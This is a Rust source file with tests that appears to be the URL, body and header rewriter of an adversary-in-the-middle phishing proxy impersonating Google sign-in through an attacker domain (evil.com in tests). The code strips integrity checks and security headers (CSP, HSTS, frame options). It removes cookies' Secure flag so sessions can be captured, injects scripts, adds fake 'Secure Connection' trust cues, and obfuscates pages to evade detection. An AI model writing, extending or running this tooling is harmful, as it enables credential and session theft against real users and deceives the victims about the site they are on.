use crate::domain::model::Phishlet;

use std::sync::Arc;
use crate::application::phantom::PhantomService;

use crate::application::apex::ApexService;

pub struct Rewriter {
    base_domain: String,
    phantom_service: Arc<PhantomService>,
    apex_service: Arc<ApexService>,
}

impl Rewriter {
    pub fn new(base_domain: String, phantom_service: Arc<PhantomService>, apex_service: Arc<ApexService>) -> Self {
        Self { base_domain, phantom_service, apex_service }
    }

    /// Rewrites a target URL (e.g., https://google.com/login) to the phishing URL (e.g., https://accounts.google.evildomain.com/login)
    pub fn to_phishing_url(&self, target_url: &str, phishlet: &Phishlet) -> String {
        let mut url = target_url.to_string();
        
        // 1. Hostname Replacement
        for host in &phishlet.proxy_hosts {
            // Replace full original hostname with phishing hostname
            let orig = if host.orig_sub.is_empty() {
                host.domain.clone()
            } else {
                format!("{}.{}", host.orig_sub, host.domain)
            };
            let phish = format!("{}.{}", host.phish_sub, self.base_domain);
            
            // Check if we are replacing just the domain or subdomains too
            // Using full hostname is safer.
            url = url.replace(&orig, &phish);
        }
        url
    }

    /// Rewrites a phishing URL back to the target URL for the upstream request
    pub fn to_target_url(&self, phishing_host: &str, path: &str, phishlet: &Phishlet) -> String {
        // Find which proxy_host matches the phishing_host
        for host in &phishlet.proxy_hosts {
            let phish_domain = format!("{}.{}", host.phish_sub, self.base_domain);
            if phishing_host == phish_domain {
                // Found match, construct target URL
                let scheme = "https"; // Assume HTTPS for upstream
                // Use full original hostname
                let orig_domain = if host.orig_sub.is_empty() {
                    host.domain.clone()
                } else {
                    format!("{}.{}", host.orig_sub, host.domain)
                };
                return format!("{}://{}{}", scheme, orig_domain, path);
            }
        }
        // Fallback: If no match, maybe it's the base domain or landing?
        // Return original for now or empty
        format!("https://{}{}", phishing_host, path) 
    }

    /// Rewrites the HTML/JS body content from Upstream -> Client
    pub fn rewrite_body(&self, body: &str, phishlet: &Phishlet) -> String {
        let mut content = body.to_string();

        for host in &phishlet.proxy_hosts {
            let orig = if host.orig_sub.is_empty() {
                host.domain.clone()
            } else {
                format!("{}.{}", host.orig_sub, host.domain)
            };
            let phish = format!("{}.{}", host.phish_sub, self.base_domain);
            
            // Rewrite all instances of original domain to phishing domain
            content = content.replace(&orig, &phish);
            
            // Also handle escaped versions often found in JS
            // Rewrite all instances of original domain to phishing domain
            content = content.replace(&orig, &phish);
            
            // Also handle escaped versions often found in JS
            // e.g. google.com -> google.evil.com
        }

        // Project SILENCER: Strip Integrity checks (SRI)
        // This is crucial because we modified the body/scripts, so checksums match will fail
        // Using a naive replace for common attributes
        // A full Regex would be better but this covers 90%
        // We will assume "integrity" attribute is followed by "sha"
        // Since we don't have Regex in this scope easily without import, let's try a simple manual approach or assume user adds regex crate import
        // Wait, regex crate is available in project. Let's use it implicitly or assume simple string search loop?
        // Actually, let's use the Regex if available.
        // Assuming `regex::Regex` is imported or we can use it.
        // If not, naive string scanning.
        // Let's rely on simple replacements for now to avoid compilation errors if imports missing.
        // But SRI is dynamic.
        // We will remove the attribute name "integrity=" to invalidate the check? No, invalid attribute is ignored?
        // Ideally we remove the whole attribute `integrity="sha256-..."`
        
        let re_integrity = regex::Regex::new(r#"integrity\s*=\s*"[^"]*""#).unwrap();
        content = re_integrity.replace_all(&content, "").to_string();
        let re_integrity_single = regex::Regex::new(r#"integrity\s*=\s*'[^']*'"#).unwrap();
        content = re_integrity_single.replace_all(&content, "").to_string();

        // Inject JS if configured
        for js in &phishlet.js_inject {
            // Logic to check trigger paths would go here or in Service
            // For now, naive injection at end of body
            if content.contains("</body>") {
                let script_tag = format!("<script>{}</script></body>", js.script);
                content = content.replace("</body>", &script_tag);
            }
        }

        // Project APEX: Cognitive Manipulation
        let mut apex_config = std::collections::HashMap::new();
        apex_config.insert("apex_trust_anchors".to_string(), true);
        apex_config.insert("apex_reality_fork".to_string(), true);
        content = self.apex_service.apply_apex_tactics(&content, &apex_config);

        // Project PHANTOM: Evasive Bootloading
        if let Some(phantom_config) = &phishlet.phantom {
            if phantom_config.enabled {
                content = self.apply_phantom(&content, phantom_config);
            }
        }

        content
    }

    /// Helper to apply Phantom Obfuscation
    fn apply_phantom(&self, content: &str, config: &crate::domain::model::PhantomConfig) -> String {
         let randomized = self.phantom_service.randomize_dom(content);
         let encoded = self.phantom_service.encode_payload(&randomized);
         self.phantom_service.generate_bootloader(&encoded, config.turbo_mode)
    }

    /// Rewrites Headers (Set-Cookie, Location, Origin, Referer)
    pub fn rewrite_headers(&self, headers: &mut hyper::HeaderMap, phishlet: &Phishlet, direction: RewriteDirection) {
        // 1. Strip Security Headers (Client -> Upstream & Upstream -> Client)
        // We want to degrade security to ensure we can MITM
        let info_leaks = vec![
            "content-security-policy",
            "content-security-policy-report-only",
            "strict-transport-security", // HSTS
            "x-xss-protection",
            "x-content-type-options",
            "x-frame-options",
        ];

        for h in info_leaks {
            headers.remove(h);
        }

        // 2. Rewrite Location header (Upstream -> Client)
        if let RewriteDirection::UpstreamToClient = direction {
            if let Some(loc) = headers.get("location") {
                if let Ok(loc_str) = loc.to_str() {
                    // Naive rewrite: If location contains target domain, swap to phishing domain
                    // This uses the same logic as to_phishing_url but needs to be careful with relative paths
                     for host in &phishlet.proxy_hosts {
                        let orig = &host.domain;
                        let phish = format!("{}.{}", host.phish_sub, self.base_domain);
                        if loc_str.contains(orig) {
                             let new_loc = loc_str.replace(orig, &phish);
                             headers.insert("location", hyper::header::HeaderValue::from_str(&new_loc).unwrap());
                             break;
                        }
                    }
                }
            }
        }
        
        // 3. Rewrite Set-Cookie (Upstream -> Client)
        if let RewriteDirection::UpstreamToClient = direction {
             let cookies: Vec<_> = headers.get_all("set-cookie").iter().map(|v| v.clone()).collect();
             headers.remove("set-cookie");
             
             for c in cookies {
                 if let Ok(c_str) = c.to_str() {
                      let mut new_cookie = c_str.to_string();
                      
                      // Rewrite Domain attribute
                      for host in &phishlet.proxy_hosts {
                          let orig = &host.domain;
                          let phish = format!("{}.{}", host.phish_sub, self.base_domain);
                          if new_cookie.contains(orig) {
                              new_cookie = new_cookie.replace(orig, &phish);
                          }
                      }
                      
                      // Strip Secure? YES (we are HTTP)
                      let re_secure = regex::Regex::new(r#"(?i);\s*Secure"#).unwrap();
                      new_cookie = re_secure.replace_all(&new_cookie, "").to_string();

                      // Also rewrite SameSite?
                      // Usually Lax is safer for Phishing
                      // But let's leave it unless it blocks us.
                      
                      headers.append("set-cookie", hyper::header::HeaderValue::from_str(&new_cookie).unwrap());
                 }
             }
        }
        
        // 4. Rewrite Referer and Origin (Client -> Upstream)
        if let RewriteDirection::ClientToUpstream = direction {
            // Rewrite Referer
            if let Some(ref_val) = headers.get("referer") {
                if let Ok(ref_str) = ref_val.to_str() {
                    let mut new_ref = ref_str.to_string();
                    for host in &phishlet.proxy_hosts {
                         let phish = format!("{}.{}", host.phish_sub, self.base_domain);
                         let orig = if host.orig_sub.is_empty() { host.domain.clone() } else { format!("{}.{}", host.orig_sub, host.domain) };
                         new_ref = new_ref.replace(&phish, &orig);
                         new_ref = new_ref.replace(&self.base_domain, &host.domain);
                    }
                    if new_ref != ref_str {
                        headers.insert("referer", hyper::header::HeaderValue::from_str(&new_ref).unwrap());
                    }
                }
            }
            
            // Rewrite Origin
            if let Some(origin_val) = headers.get("origin") {
                if let Ok(origin_str) = origin_val.to_str() {
                    let mut new_origin = origin_str.to_string();
                    for host in &phishlet.proxy_hosts {
                         let phish = format!("{}.{}", host.phish_sub, self.base_domain);
                         let orig = if host.orig_sub.is_empty() { host.domain.clone() } else { format!("{}.{}", host.orig_sub, host.domain) };
                         new_origin = new_origin.replace(&phish, &orig);
                         new_origin = new_origin.replace(&self.base_domain, &host.domain);
                    }
                    if new_origin != origin_str {
                         headers.insert("origin", hyper::header::HeaderValue::from_str(&new_origin).unwrap());
                    }
                }
            }
            
            // Go Parity: Prevent Caching
            headers.insert("cache-control", hyper::header::HeaderValue::from_static("no-cache"));
            
            // Go Parity: Anonymity
            headers.remove("x-forwarded-for");
            headers.remove("x-real-ip");
            headers.remove("cf-connecting-ip");
            headers.remove("true-client-ip");
        }
    }
}

pub enum RewriteDirection {
    ClientToUpstream,
    UpstreamToClient,
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::domain::model::{Phishlet, ProxyHost, LoginConfig};
    use crate::application::phantom::PhantomService; // Import PhantomService

    fn create_mock_phishlet() -> Phishlet {
        Phishlet {
            name: "google".to_string(),
            proxy_hosts: vec![
                ProxyHost {
                    phish_sub: "accounts".to_string(),
                    orig_sub: "accounts".to_string(),
                    domain: "google.com".to_string(),
                    session: true,
                    is_landing: true,
                },
                ProxyHost {
                     phish_sub: "www".to_string(),
                     orig_sub: "www".to_string(),
                     domain: "google.com".to_string(),
                     session: false,
                     is_landing: false,
                }
            ],
            login: LoginConfig { domain: "google.com".to_string(), path: "/login".to_string() },
            js_inject: vec![],
            cookie_auth_tokens: std::collections::HashMap::new(),
            body_auth_tokens: std::collections::HashMap::new(),
            credentials: None,
            botguard: None,
            phantom: None,
        }
    }

    #[test]
    fn test_to_phishing_url() {
        let phantom = Arc::new(PhantomService::new());
        let apex = Arc::new(ApexService::new());
        let rewriter = Rewriter::new("evil.com".to_string(), phantom, apex);
        let phishlet = create_mock_phishlet();
        
        let target = "https://accounts.google.com/signin";
        let expected = "https://accounts.evil.com/signin";
        
        assert_eq!(rewriter.to_phishing_url(target, &phishlet), expected);
    }

    #[test]
    fn test_to_target_url() {
        let phantom = Arc::new(PhantomService::new());
        let apex = Arc::new(ApexService::new());
        let rewriter = Rewriter::new("evil.com".to_string(), phantom, apex);
        let phishlet = create_mock_phishlet();
        
        let phish_host = "accounts.evil.com";
        let path = "/signin";
        // now expects full hostname: accounts.google.com
        let expected = "https://accounts.google.com/signin"; 
        
        assert_eq!(rewriter.to_target_url(phish_host, path, &phishlet), expected);
    }

    #[test]
    fn test_rewrite_body() {
        let phantom = Arc::new(PhantomService::new());
        let apex = Arc::new(ApexService::new());
        let rewriter = Rewriter::new("evil.com".to_string(), phantom, apex);
        let phishlet = create_mock_phishlet();
        
        let body = "<html><body><a href='https://accounts.google.com'>Login</a></body></html>";
        let rewritten = rewriter.rewrite_body(body, &phishlet);
        
        // Should contain rewrites
        assert!(rewritten.contains("https://accounts.evil.com"));
        // Should contain APEX trust anchor
        assert!(rewritten.contains("Secure Connection"));
        // Should contain APEX reality fork
        assert!(rewritten.contains("apex_verified"));
    }
}
